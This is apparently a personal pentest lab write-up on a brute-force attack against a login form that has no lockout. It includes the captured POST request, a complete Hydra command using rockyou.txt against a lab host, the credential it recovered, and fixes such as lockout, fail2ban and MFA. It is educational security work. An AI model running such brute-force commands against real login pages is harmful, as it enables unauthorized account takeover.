# Writeup 04 — Brute Force Attack on Login Panel
**Project: The Insider Threat**

---

## Objective

Parallel to the SQL Injection testing, I checked whether the login form had any protections against automated credential guessing — rate limiting, account lockout, or CAPTCHA. If none of these are present, the login panel is open to brute force regardless of how strong the passwords are.

---

## Confirming No Lockout

Before running any tool I confirmed manually: submitted 20 consecutive failed logins in quick succession from the browser. The form kept accepting requests with no error about too many attempts, no timeout, no CAPTCHA challenge. No lockout exists.

This single observation is enough to classify the application as vulnerable to brute force — the tool just demonstrates how quickly it can be exploited.

---

## Capturing the Login Request — Burp Suite

To configure Hydra correctly I needed to know the exact POST parameter names and what the failed login response looks like. I intercepted the login form submission in Burp Suite:

```http
POST /login.php HTTP/1.1
Host: 192.168.56.101
Content-Type: application/x-www-form-urlencoded

username=test&password=test&Login=Login
```

Failed login response body contained: `Login failed`

That string becomes Hydra's failure indicator — it checks every response for this string, and when it's absent, the login succeeded.

---

## Hydra — HTTP POST Form Attack

```bash
hydra \
 -l admin \
 -P /usr/share/wordlists/rockyou.txt \
 192.168.56.101 \
 http-post-form \
 '/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed' \
 -V -t 16 \
 -o hydra_results.txt
```

**Breaking down the form parameter string:**

```
'/login.php : username=^USER^&password=^PASS^&Login=Login : Login failed'
 ↑ ↑ ↑
 URL path POST body with placeholders Failure string
```

Hydra replaces `^USER^` and `^PASS^` with each candidate from the wordlists. If the response does not contain `Login failed`, it reports a valid credential.

**Result:**
```
[80][http-post-form] host: 192.168.56.101 login: admin password: password
1 valid password found — completed in 44 seconds
```

`password` is entry number 2 in `rockyou.txt`. The attack completed in under a minute.

---

## Why rockyou.txt Works So Well

`rockyou.txt` contains 14 million passwords extracted from a real 2009 data breach where passwords were stored in plaintext. Because it contains passwords that real people actually chose, it covers an enormous proportion of weak credentials in use today. The word `password` alone accounts for millions of real accounts across various breach datasets.

Without rate limiting, Hydra tested approximately 16 passwords per second in this configuration. Against a server with no throttling and a faster connection, this number climbs significantly higher.

---

## What No Lockout Means in Practice

| Scenario | Time to Try All of rockyou.txt |
|----------|-------------------------------|
| 16 threads, no rate limit | ~12 minutes |
| 64 threads, no rate limit | ~3 minutes |
| With lockout after 5 attempts | Effectively impossible |
| With MFA | Credentials irrelevant |

The absence of any lockout mechanism means an attacker has unlimited attempts at full speed. The only thing standing between them and access is whether the password appears in a wordlist — and for most real users, it does.

---

## Impact

Any account with a password in a common wordlist can be compromised with no resistance. The attack leaves no application-level trace — failed logins are not counted, flagged, or rate-limited. A real attacker could run this undetected against every username in the database.

---

## Fix

Layered controls — no single one is sufficient alone:

**Account lockout (application-level):**
```php
// After 5 consecutive failures, lock account for 15 minutes
// Store attempt count per username in DB with timestamp
if ($failed_attempts[$username] >= 5) {
 // Block login, log event, optionally alert user
}
```

**IP-level rate limiting — fail2ban:**
```ini
# /etc/fail2ban/jail.local
[apache-auth]
enabled = true
maxretry = 5
bantime = 900
findtime = 300
```

**Multi-Factor Authentication:**
MFA is the single most effective control. Even if credentials are recovered by brute force, dictionary attack, or any other means, the attacker cannot authenticate without the second factor. TOTP apps (Google Authenticator, Authy) are free to implement and eliminate this attack class entirely.

---

_@kayShahbaaz (kayn0x)_